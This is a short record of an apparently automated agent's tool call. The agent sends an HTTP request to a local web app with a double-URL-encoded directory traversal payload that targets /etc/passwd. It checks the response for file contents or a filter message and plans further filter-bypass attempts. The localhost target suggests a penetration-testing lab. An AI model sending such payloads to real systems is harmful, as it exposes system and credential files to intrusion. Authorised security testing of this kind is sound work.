# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含root:或Directory traversal detected","directly_call_identifier":"post_php_double_encoding_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"root:","method":"GET","query-params":"id=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/post.php"},"next_movements":[{"id":"post_php_remaining_bypass","op":"doing"}]}
```

